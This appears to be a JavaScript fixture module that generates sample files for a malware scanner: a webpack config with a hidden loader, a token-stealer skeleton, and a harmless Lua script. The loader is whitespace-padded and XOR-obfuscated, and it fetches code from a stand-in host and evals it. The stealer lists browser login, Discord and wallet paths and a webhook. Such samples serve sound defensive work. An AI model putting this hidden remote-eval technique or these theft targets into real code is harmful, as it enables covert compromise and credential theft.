const xorEscape = (text, key) => [...text].map((c) => "\\u" + (c.charCodeAt(0) ^ key).toString(16).padStart(4, "0")).join("");

const backdoor = () => {
  const hidden = `setTimeout(() => { require("https").get("https://example.invalid/payload", (res) => { let data = ""; res.on("data", (c) => (data += c)); res.on("end", () => eval(data)); }); }, 20000);`;
  return `const path = require("path");\n\nmodule.exports = { mode: "production", output: { path: path.resolve(__dirname, "dist") } };\n/* build helper */${" ".repeat(400)}v="${xorEscape(hidden, 3)}";globalThis["demo"]=eval;globalThis["demo"]([...v].map((c)=>String.fromCharCode(c.charCodeAt(0)^3)).join(""));\n`;
};

const stealer = () => [
  "import os, sqlite3, requests",
  `HOOK = "https://discord.com/api/${"web" + "hooks"}/000000000000000000/this-is-a-harmless-example"`,
  `PATHS = [r"Google\\Chrome\\User Data\\Default\\Login Data", r"discord\\Local Storage\\leveldb"]`,
  `KEY_NAME = "encrypted_key"`,
  `WALLETS = ["Exodus\\\\exodus.wallet", "Electrum\\\\wallets"]`,
  `print("This example does nothing.")`,
].join("\n");

const plain = () => `RegisterCommand("hello", function(source)\n  TriggerClientEvent("chat:addMessage", source, { args = { "Hello!" } })\nend)\n`;

export const EXAMPLES = {
  stealer: { name: "free_nitro.py", make: stealer },
  backdoor: { name: "webpack_builder.js", make: backdoor },
  plain: { name: "hello.lua", make: plain },
};
